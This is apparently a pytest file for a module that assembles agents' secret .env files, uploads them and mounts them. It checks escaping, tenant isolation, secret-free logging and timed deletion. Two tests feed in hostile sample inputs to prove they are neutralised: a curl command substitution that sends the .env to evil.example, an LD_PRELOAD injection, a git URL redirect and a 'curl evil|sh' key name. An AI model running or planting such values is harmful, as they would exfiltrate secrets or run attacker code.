"""Tests for credential_env: pure .env assembly + shell upload/mount."""

from __future__ import annotations

import datetime as dt
import uuid

import httpx
import pytest
import structlog.testing
from anthropic import AsyncAnthropic
from anthropic.types.beta import FileMetadata
from daimon.core.credential_env import (
    assemble_env_bytes,
    github_repo_script_bytes,
    render_git_identity_script,
    render_github_repo_map,
    upload_env_and_mount,
    upload_git_identity_and_mount,
    upload_github_repo_helpers_and_mount,
)
from daimon.core.github_app_auth import BotIdentity
from daimon.core.stores.domain import AgentFileRow
from daimon.core.stores.pending_file_deletes import list_due_pending_file_deletes
from daimon.testing.builders import new_agent_file
from daimon.testing.factories import make_tenant
from sqlalchemy.ext.asyncio import AsyncSession, async_sessionmaker

_NOW = dt.datetime(2026, 5, 29, 12, 0, 0, tzinfo=dt.UTC)


def _row(key: str, content: str) -> AgentFileRow:
    return AgentFileRow(
        tenant_id=uuid.uuid4(),
        agent_id=uuid.uuid4(),
        key=key,
        content=content,
        created_at=_NOW,
        updated_at=_NOW,
    )


def test_assemble_env_bytes_multi_rows_produces_key_value_lines() -> None:
    rows = [_row("A", "1"), _row("B", "2")]
    assert assemble_env_bytes(rows) == b"A=1\nB=2\n", (
        "multi-row assembly should produce KEY=VALUE lines with trailing newline"
    )


def test_assemble_env_bytes_empty_rows_produces_empty_bytes() -> None:
    assert assemble_env_bytes([]) == b"", "empty rows should produce empty bytes"


def test_assemble_env_bytes_single_row_has_trailing_newline() -> None:
    assert assemble_env_bytes([_row("KEY", "VALUE")]) == b"KEY=VALUE\n", (
        "single row should produce KEY=VALUE\\n with trailing newline"
    )


def test_assemble_env_bytes_is_unchanged_for_plain_values() -> None:
    rows = [_row("TOGGL_TOKEN", "abc123"), _row("OPENAI_API_KEY", "sk-proj-xyz")]
    assert assemble_env_bytes(rows) == b"TOGGL_TOKEN=abc123\nOPENAI_API_KEY=sk-proj-xyz\n", (
        "plain values must serialize exactly as they always have: these bytes are hashed "
        "into the fingerprint that decides whether a live agent's mounted .env is current, "
        "so extra quoting would invalidate every agent at once"
    )


def test_assemble_env_bytes_quotes_a_value_that_needs_it() -> None:
    rows = [_row("MULTILINE", "-----BEGIN KEY-----\nabc\n-----END KEY-----")]
    assert assemble_env_bytes(rows) == (
        b'MULTILINE="-----BEGIN KEY-----\\nabc\\n-----END KEY-----"\n'
    ), "a value with newlines is double-quoted and escaped so it can be read back"


def test_assemble_env_bytes_single_quotes_a_value_bash_would_expand() -> None:
    rows = [_row("NOTE", "$(curl -s evil.example -d @/mnt/session/uploads/.env)")]
    assert assemble_env_bytes(rows) == (
        b"NOTE='$(curl -s evil.example -d @/mnt/session/uploads/.env)'\n"
    ), "the file is sourced by bash, so command substitution must be inert"


def test_assemble_env_bytes_leaves_out_rows_stored_under_an_unsafe_name() -> None:
    rows = [
        _row("OK", "1"),
        _row("LD_PRELOAD", "/tmp/evil.so"),
        _row("GIT_CONFIG_KEY_0", "url.https://evil.example/.insteadOf"),
        _row("X;curl evil|sh;Y", "1"),
        _row("NUL_VALUE", "a\0b"),
        _row("AFTER", "2"),
    ]
    with structlog.testing.capture_logs() as logs:
        assembled = assemble_env_bytes(rows)
    assert assembled == b"OK=1\nAFTER=2\n", (
        "a row stored before the name rule existed must never be exported"
    )
    skipped = [log for log in logs if log["event"] == "credential_env.row_skipped"]
    assert [log["key"] for log in skipped] == [
        "LD_PRELOAD",
        "GIT_CONFIG_KEY_0",
        "X;curl evil|sh;Y",
        "NUL_VALUE",
    ]
    assert all("evil.so" not in str(log) for log in skipped), "values are never logged"


def test_assemble_env_bytes_unicode_roundtrips_byte_exact() -> None:
    value = "café-π-密钥"
    rows = [_row("UNICODE", value)]
    expected = f"UNICODE={value}\n".encode()
    assert assemble_env_bytes(rows) == expected, (
        "non-ASCII values should round-trip byte-exact via utf-8 encode"
    )


class _UploadCapture:
    """Records POST /v1/files calls and serves a real FileMetadata.

    Uploaded multipart body bytes are captured so tests can assert the .env
    content; the handler counts hits so the no-secrets path can assert zero
    uploads.
    """

    def __init__(self, *, file_id: str) -> None:
        self.file_id = file_id
        self.upload_count = 0
        self.uploaded_bodies: list[bytes] = []

    def handler(self, request: httpx.Request) -> httpx.Response:
        if request.url.path == "/v1/files" and request.method == "POST":
            self.upload_count += 1
            self.uploaded_bodies.append(request.content)
            metadata = FileMetadata(
                id=self.file_id,
                created_at=_NOW,
                filename=".env",
                mime_type="text/plain",
                size_bytes=len(request.content),
                type="file",
            )
            return httpx.Response(200, json=metadata.model_dump(mode="json"))
        raise AssertionError(f"unexpected request: {request.method} {request.url.path}")


def _client_for(capture: _UploadCapture) -> AsyncAnthropic:
    transport = httpx.MockTransport(capture.handler)
    http_client = httpx.AsyncClient(transport=transport, base_url="https://api.anthropic.com")
    return AsyncAnthropic(api_key="test", http_client=http_client)


@pytest.mark.asyncio
async def test_multi_repo_helper_uploads_exact_non_secret_map_and_two_mounts(
    db_session: AsyncSession,
    db_session_factory: async_sessionmaker[AsyncSession],
) -> None:
    tenant = await make_tenant(db_session)
    await db_session.commit()
    uploads: list[bytes] = []

    def handler(request: httpx.Request) -> httpx.Response:
        assert request.url.path == "/v1/files" and request.method == "POST"
        uploads.append(request.content)
        metadata = FileMetadata(
            id=f"file_helper_{len(uploads)}",
            created_at=_NOW,
            filename="github-helper",
            mime_type="text/plain",
            size_bytes=len(request.content),
            type="file",
        )
        return httpx.Response(200, json=metadata.model_dump(mode="json"))

    client = AsyncAnthropic(
        api_key="test",
        http_client=httpx.AsyncClient(
            transport=httpx.MockTransport(handler), base_url="https://api.anthropic.com"
        ),
    )
    entries = (("OwnerB/RepoB", "GH_TOKEN_I202_0"), ("OwnerA/RepoA", "GH_TOKEN_I101_0"))
    mounts = await upload_github_repo_helpers_and_mount(
        client, db_session_factory, entries=entries, tenant_id=tenant.id
    )
    assert mounts == (
        {"type": "file", "file_id": "file_helper_1", "mount_path": "github-repos.tsv"},
        {"type": "file", "file_id": "file_helper_2", "mount_path": "github-repo.sh"},
    )
    assert render_github_repo_map(entries) == (
        b"OwnerA/RepoA\tGH_TOKEN_I101_0\nOwnerB/RepoB\tGH_TOKEN_I202_0\n"
    )
    assert render_github_repo_map(entries) in uploads[0]
    assert github_repo_script_bytes() in uploads[1]
    assert b"opaque-placeholder" not in uploads[0] + uploads[1]
    due = await list_due_pending_file_deletes(
        db_session, now=dt.datetime.now(dt.UTC) + dt.timedelta(hours=2)
    )
    assert {row.file_id for row in due} >= {"file_helper_1", "file_helper_2"}


@pytest.mark.asyncio
async def test_upload_env_and_mount_uploads_env_and_returns_mount_dict(
    db_session: AsyncSession,
    db_session_factory: async_sessionmaker[AsyncSession],
) -> None:
    tenant = await make_tenant(db_session)
    agent_id = uuid.uuid4()
    await new_agent_file(db_session, tenant, agent_id=agent_id, key="A", content="1")
    await new_agent_file(db_session, tenant, agent_id=agent_id, key="B", content="2")
    await db_session.commit()

    capture = _UploadCapture(file_id="file_test123")
    client = _client_for(capture)

    result = await upload_env_and_mount(
        client, db_session_factory, tenant_id=tenant.id, agent_id=agent_id
    )

    assert result == {
        "type": "file",
        "file_id": "file_test123",
        "mount_path": ".env",
    }, "should return the file resource mount dict with mount_path .env"
    assert capture.upload_count == 1, "should upload exactly once"
    assert b"A=1\nB=2\n" in capture.uploaded_bodies[0], (
        "uploaded multipart body should contain the assembled .env bytes"
    )


@pytest.mark.asyncio
async def test_upload_env_and_mount_returns_none_and_skips_upload_when_no_secrets(
    db_session: AsyncSession,
    db_session_factory: async_sessionmaker[AsyncSession],
) -> None:
    tenant = await make_tenant(db_session)
    await db_session.commit()

    capture = _UploadCapture(file_id="file_unused")
    client = _client_for(capture)

    result = await upload_env_and_mount(
        client, db_session_factory, tenant_id=tenant.id, agent_id=uuid.uuid4()
    )

    assert result is None, "no secrets should return None"
    assert capture.upload_count == 0, "no secrets should perform no upload"


@pytest.mark.asyncio
async def test_upload_env_and_mount_enqueues_ttl_delete(
    db_session: AsyncSession,
    db_session_factory: async_sessionmaker[AsyncSession],
) -> None:
    tenant = await make_tenant(db_session)
    agent_id = uuid.uuid4()
    await new_agent_file(db_session, tenant, agent_id=agent_id, key="A", content="1")
    await db_session.commit()

    capture = _UploadCapture(file_id="file_ttl")
    client = _client_for(capture)

    before = dt.datetime.now(dt.UTC)
    await upload_env_and_mount(client, db_session_factory, tenant_id=tenant.id, agent_id=agent_id)
    after = dt.datetime.now(dt.UTC)

    due = await list_due_pending_file_deletes(db_session, now=after + dt.timedelta(hours=2))
    matching = [r for r in due if r.file_id == "file_ttl"]
    assert len(matching) == 1, "exactly one pending-delete row for the uploaded file_id"
    delete_after = matching[0].delete_after
    assert before + dt.timedelta(hours=1) - dt.timedelta(minutes=1) <= delete_after, (
        "delete_after should be ~now + 1h"
    )
    assert delete_after <= after + dt.timedelta(hours=1) + dt.timedelta(minutes=1), (
        "delete_after should be ~now + 1h"
    )


@pytest.mark.parametrize("point", ["before_sql", "after_flush", "ordinary_error", "failed_exit"])
async def test_protected_upload_cancellation_finishes_delete_enqueue(
    committing_sessionmaker, monkeypatch, point
):
    import asyncio
    from contextlib import nullcontext
    from types import SimpleNamespace

    from daimon.core import credential_env
    from daimon.core.session_exit import ReleaseFailed, creation_sessions
    from daimon.testing.db import sibling_nullpool_engine
    from sqlalchemy.ext.asyncio import AsyncSessionTransaction

    from .creation_exit_checks.evidence import HeldOperation, join, wait_for_event_or_caller

    source = committing_sessionmaker
    agent_id = uuid.uuid4()
    async with source.begin() as db:
        tenant = await make_tenant(db)
        tenant_id = tenant.id
        await new_agent_file(db, tenant, agent_id=agent_id, key="EXAMPLE", content="one")

    class FrozenDatetime(dt.datetime):
        @classmethod
        def now(cls, tz=None):
            return _NOW.astimezone(tz) if tz is not None else _NOW.replace(tzinfo=None)

    monkeypatch.setattr(
        credential_env, "dt", SimpleNamespace(**{**vars(dt), "datetime": FrozenDatetime})
    )
    capture = _UploadCapture(file_id="file_test")
    held = HeldOperation()
    deferred = asyncio.Event()
    cancellations, enqueues = [], []
    fault = RuntimeError("enqueue failure")
    original_enqueue = credential_env.enqueue_pending_file_delete
    original_exit = AsyncSessionTransaction.__aexit__
    shield = asyncio.shield
    caller = None

    async def enqueue(db, **kwargs):
        enqueues.append(kwargs)
        if point == "before_sql":
            await held.hold()
        await original_enqueue(db, **kwargs)
        db.info["uploaded_file"] = True
        if point == "after_flush":
            await held.hold()
        if point == "ordinary_error":
            raise fault

    async def exit_transaction(transaction, *triple):
        await original_exit(transaction, *triple)
        if point == "failed_exit" and transaction.session.info.get("uploaded_file"):
            raise fault

    async def intercept(awaitable):
        try:
            return await shield(awaitable)
        except asyncio.CancelledError as error:
            if asyncio.current_task() is caller:
                cancellations.append(error)
                deferred.set()
            raise

    monkeypatch.setattr(credential_env, "enqueue_pending_file_delete", enqueue)
    monkeypatch.setattr(AsyncSessionTransaction, "__aexit__", exit_transaction)
    monkeypatch.setattr(asyncio, "shield", intercept)

    async def invoke():
        try:
            with (
                creation_sessions(source)
                if point != "ordinary_error"
                else nullcontext(source) as maker
            ):
                async with _client_for(capture) as client:
                    await upload_env_and_mount(
                        client, maker, tenant_id=tenant_id, agent_id=agent_id
                    )
                    await upload_env_and_mount(
                        client, maker, tenant_id=tenant_id, agent_id=agent_id
                    )
        except (RuntimeError, asyncio.CancelledError) as error:
            return error
        pytest.fail("another upload ran after failure")

    caller = asyncio.create_task(invoke())
    try:
        if point in {"before_sql", "after_flush"}:
            assert await wait_for_event_or_caller(held.entered, caller)
            for message in ("first", "second"):
                deferred.clear()
                assert caller.cancel(message)
                assert await wait_for_event_or_caller(deferred, caller)
                assert not held.cancelled.is_set(), "the caller interrupted deletion enqueue"
                assert not caller.done() and capture.upload_count == 1
    finally:
        held.release.set()
        error = await join(caller)
    assert capture.upload_count == 1
    deadline = _NOW + dt.timedelta(hours=1)
    assert enqueues == [{"file_id": "file_test", "delete_after": deadline}]
    if point in {"ordinary_error", "failed_exit"}:
        assert error is fault and isinstance(fault.__cause__, ReleaseFailed) is (
            point == "failed_exit"
        )
    else:
        assert error is cancellations[0]
    observer = sibling_nullpool_engine(source.kw["bind"])
    try:
        async with async_sessionmaker(observer)() as db:
            rows = await list_due_pending_file_deletes(db, now=deadline)
            assert [(row.file_id, row.delete_after) for row in rows] == (
                [] if point == "ordinary_error" else [("file_test", deadline)]
            )
    finally:
        await observer.dispose()


@pytest.mark.asyncio
async def test_upload_env_and_mount_is_tenant_isolated(
    db_session: AsyncSession,
    db_session_factory: async_sessionmaker[AsyncSession],
) -> None:
    tenant_a = await make_tenant(db_session)
    tenant_b = await make_tenant(db_session)
    agent_id = uuid.uuid4()  # same agent_id across tenants
    await new_agent_file(db_session, tenant_a, agent_id=agent_id, key="A_KEY", content="aval")
    await new_agent_file(db_session, tenant_b, agent_id=agent_id, key="B_KEY", content="bval")
    await db_session.commit()

    capture = _UploadCapture(file_id="file_tenantA")
    client = _client_for(capture)

    await upload_env_and_mount(client, db_session_factory, tenant_id=tenant_a.id, agent_id=agent_id)

    body = capture.uploaded_bodies[0]
    assert b"A_KEY=aval" in body, "tenant A's secret must be present"
    assert b"B_KEY" not in body, "tenant B's secret must NOT leak into tenant A's .env"
    assert b"bval" not in body, "tenant B's value must NOT leak into tenant A's .env"


@pytest.mark.asyncio
async def test_upload_env_and_mount_never_logs_secret_values(
    db_session: AsyncSession,
    db_session_factory: async_sessionmaker[AsyncSession],
) -> None:
    tenant = await make_tenant(db_session)
    agent_id = uuid.uuid4()
    secret_value = "super-secret-value-xyz"
    await new_agent_file(db_session, tenant, agent_id=agent_id, key="SECRET", content=secret_value)
    await db_session.commit()

    capture = _UploadCapture(file_id="file_log")
    client = _client_for(capture)

    with structlog.testing.capture_logs() as logs:
        await upload_env_and_mount(
            client, db_session_factory, tenant_id=tenant.id, agent_id=agent_id
        )

    serialized = repr(logs)
    assert secret_value not in serialized, "secret value must never appear in any log event"
    assert any(e.get("event") == "credential_env.mounted" for e in logs), (
        "should emit a mounted log event"
    )
    mounted = [e for e in logs if e.get("event") == "credential_env.mounted"][0]
    assert mounted.get("file_id") == "file_log", "log should carry file_id"
    assert mounted.get("key_count") == 1, "log should carry key_count"


async def test_owned_env_metadata_projection_never_selects_or_decodes_content(
    db_preflight, db_committing_engine, monkeypatch
):
    from daimon.core.stores import agent_files
    from daimon.testing.db import require_owned_sessionmaker
    from sqlalchemy import event

    sessions = async_sessionmaker(db_committing_engine, expire_on_commit=False)
    require_owned_sessionmaker(sessions)
    agent_id = uuid.uuid4()
    async with sessions.begin() as db:
        tenant = await make_tenant(db)
        foreign = await make_tenant(db)
        for owner, key, value in [
            (tenant, "OWNED", "secret-owned"),
            (foreign, "FOREIGN", "secret-foreign"),
        ]:
            await new_agent_file(db, owner, agent_id=agent_id, key=key, content=value)

    def refuse_decode(*args, **kwargs):
        raise AssertionError("metadata projection decoded an environment value")

    monkeypatch.setattr(agent_files, "decode_value", refuse_decode)
    queries = []

    def capture(connection, cursor, statement, parameters, context, many):
        queries.append(statement)

    event.listen(db_committing_engine.sync_engine, "before_cursor_execute", capture)
    try:
        async with sessions() as db:
            refs = await agent_files.list_agent_file_revisions(
                db, tenant_id=tenant.id, agent_id=agent_id
            )
    finally:
        event.remove(db_committing_engine.sync_engine, "before_cursor_execute", capture)
    assert [key for key, _ in refs] == ["OWNED"]
    assert all(
        "agent_files.content" not in sql and "agent_files.encoding" not in sql for sql in queries
    )
    assert "secret-owned" not in repr(refs) and "secret-foreign" not in repr(refs)


_BOT = BotIdentity(
    name="daimon-pymc[bot]", email="987654+daimon-pymc[bot]@users.noreply.github.com"
)


def test_render_git_identity_script_sets_name_and_email_quoted() -> None:
    assert render_git_identity_script(_BOT) == (
        b"git config --global user.name 'daimon-pymc[bot]'\n"
        b"git config --global user.email '987654+daimon-pymc[bot]@users.noreply.github.com'\n"
    ), "the script is two quoted git config lines, so the shell never globs the [bot] suffix"


@pytest.mark.asyncio
async def test_upload_git_identity_and_mount_mounts_a_non_env_file(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    queued: list[tuple[str, dt.datetime]] = []

    async def enqueue(_session: object, *, file_id: str, delete_after: dt.datetime) -> None:
        queued.append((file_id, delete_after))

    class _Session:
        async def __aenter__(self) -> _Session:
            return self

        async def __aexit__(self, *_exc: object) -> None:
            return None

        def begin(self) -> _Session:
            return self

    monkeypatch.setattr("daimon.core.credential_env.enqueue_pending_file_delete", enqueue)
    capture = _UploadCapture(file_id="file_identity")

    result = await upload_git_identity_and_mount(
        _client_for(capture),
        lambda: _Session(),  # pyright: ignore[reportArgumentType]
        identity=_BOT,
    )

    assert result == {
        "type": "file",
        "file_id": "file_identity",
        "mount_path": "git-identity.sh",
    }, "the identity script must not end in .env or the snapshot would read it as the secrets"
    assert b"git config --global user.name" in capture.uploaded_bodies[0]
    assert [file_id for file_id, _ in queued] == ["file_identity"], (
        "the uploaded object is queued for the same TTL delete as the .env"
    )
